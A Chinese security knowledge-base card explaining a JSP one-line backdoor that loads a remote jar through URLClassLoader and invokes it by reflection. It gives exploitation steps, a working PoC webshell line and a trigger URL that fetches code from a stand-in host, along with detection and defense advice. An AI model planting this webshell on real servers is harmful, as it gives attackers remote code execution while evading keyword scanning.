---
id: web-java-classloader-urlclassloader-remote-jar-jsp-oneliner
title: JSP 一句话 URLClassLoader 远程类加载后门：Class.forName(name, true, new URLClassLoader(new URL[]{new URL(request.getParameter(u))})) 并 getMethods()[0].invoke(null, parameterMap)，?u=远程 jar
type: scenario
domain: web
path: web/java/classloader
technique: jsp-urlclassloader-remote-jar-one-liner
tags:
- java
- jsp
- webshell
- classloader
- urlclassloader
- remote-loading
- reflection
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1460
  verified_at: '2026-12-21T06:56:38+08:00'
  notes: 已对照原文（含15张截图）核对：Class.forName 三参数 URLClassLoader 一句话后门、getMethods()[0].invoke(null, parameterMap)、?u=http://somesite.com/some.jar&password=A 用法与原文一致；原文未给 Load 类实现，卡内已注明。未实机复现。
url: /docs/web/java/classloader/web-java-classloader-urlclassloader-remote-jar-jsp-oneliner/
draft: false
kb_aliases:
- URLClassLoader 一句话 JSP
- 远程类加载 webshell
- Class.forName 三参数 URLClassLoader
- getMethods()[0].invoke 一句话
- u 参数远程 jar 加载
---

## 一句话结论

一行 JSP 即可构成远程类加载后门：`Class.forName("Load", true, new URLClassLoader(new URL[]{new URL(request.getParameter("u"))}))` 从请求参数 u 指定的远程 URL 加载并初始化名为 `Load` 的类，再 `.getMethods()[0].invoke(null, new Object[]{request.getParameterMap()})` 反射调用该类第一个 public 方法、把全部请求参数作为 Map 传入——攻击者把恶意 jar 放在自己的 HTTP 服务上，访问 `reflect.jsp?u=http://host/some.jar&password=A` 即可执行任意代码。

## 原理

- **Class.forName 的三参数形式**：`forName(String name, boolean initialize, ClassLoader loader)` 允许指定自定义 ClassLoader；传入 `initialize=true` 会在加载后触发类初始化（static 块）。
- **URLClassLoader 指向远程 jar**：`new java.net.URLClassLoader(new java.net.URL[]{new java.net.URL(request.getParameter("u"))})` 把请求参数 u 当作类路径 URL（如 `http://host/some.jar`），JVM 按类名在远程 jar 中找类 `Load` 并加载——恶意字节码不必写进目标 web 目录（无文件落地），只需这一行 JSP 作为加载器；jar 地址完全由攻击者控制，可随时替换。
- **反射调用**：`getMethods()[0].invoke(null, new Object[]{request.getParameterMap()})` 取该类的第一个 public 方法（`invoke` 第一参为 null 说明是 static 方法），把整个请求参数 Map 传进去；jar 内 `Load` 类的方法从 Map 里取自己的参数（如 `password`）执行逻辑，从而把 web 参数通道接进远程代码。
- **来源背景**：原文把它作为"老的利用 Java 反射技术的后门代码"，由此引出 `Class.forName` 的三参数重载与 Java 类加载机制（Bootstrap/Ext/App 三层加载器与双亲委托）——同一"取 Class 对象"的入口，把类名字符串藏进参数即可绕开 Runtime/exec 之类的关键字查杀。
- **边界**：类名固定为 `Load`（须与远程 jar 内类名一致）；`getMethods()[0]` 依赖 `Class.getMethods()` 的返回顺序（JDK 不保证顺序），实际 jar 通常只放一个期望被调用的 public static 方法；远程加载要求目标能出网访问攻击者 HTTP 服务，且 JDK 未收紧 URLClassLoader 的远程加载（原文基于 JDK 8 时代环境）。

## 触发条件

- 目标为 JSP 容器，攻击者可写入 JSP；目标可出网访问攻击者托管的 jar。
- 攻击者能提供含 `Load` 类的 jar（方法签名接收 `Map`，用静态方法）。
- JDK 允许 URLClassLoader 从 http URL 加载类（JDK 8 及以前；高版本受模块化/安全策略影响需实测）。

## 利用步骤

1. 写一行 JSP（见 PoC）。
2. 编写 `Load` 类（public static 方法，参数为 Map，从 Map 取参数执行命令等），打包成 jar，挂在攻击者 HTTP 服务器。
3. 访问 `http://target.com/reflect.jsp?u=http://host/some.jar&password=A` 触发远程加载与反射调用。

## PoC

```jsp
<%=Class.forName("Load",true,new java.net.URLClassLoader(new java.net.URL[]{new java.net.URL(request.getParameter("u"))})).getMethods()[0].invoke(null, new Object[]{request.getParameterMap()})%>
```

```
http://target.com/reflect.jsp?u=http://somesite.com/some.jar&password=A
```

原文未给出 `Load` 类的实现（jar 需攻击者自备）。

## 变体与关联

- [[web-java-rce-jsp-webshell-reflection-string-obfuscation-evasion]]、[[web-java-rce-jsp-reflect-processbuilder-base64-webshell-evasion]]：同一 "Java 反射/类加载绕过 JSP 后门检测" 主题下的反射执行命令链（Reflection + 字符串隐藏）。
- [[web-java-rce-jsp-processbuilder-bytearray-string-evasion]]：同文 ProcessBuilder 直连 + byte[] 拆串版 JSP 后门。
- [[web-java-classloader-forname-initialize-static-block-exec]]：`Class.forName` 第二参 initialize 触发 static 块的原理/利用。
- [[web-java-classloader-urlclassloader-addurl-uploaded-jar-deser-rce]]、[[web-java-rce-jsp-javac-runtime-compile-class-webshell]]：其他"远程/动态 Jar 加载"路线（前者是 addURL + 反序列化触发，后者是运行时编译）。
- 关联原理：获取 Class 对象的四种方式（类.class、对象.getClass()、Class.forName、ClassLoader.loadClass），后两种接受字符串、可藏字面量。

## 检测与防御

- 检测：JSP/日志中出现 `URLClassLoader` 与 `getParameter`、`getMethods()[0].invoke`、`Class.forName(...,true,...)` 组合；访问 URL 带 `u=http...jar` 的请求；JSP 进程向外下载 jar；源码搜索 `new java.net.URL(` + `URLClassLoader`。
- 防御：web 目录只读、禁写 JSP；出口出网白名单；RASP 监控远程 ClassLoader 加载与反射调用；文件完整性监控与 webshell 扫描；升级 JDK 并收紧远程加载/模块策略。
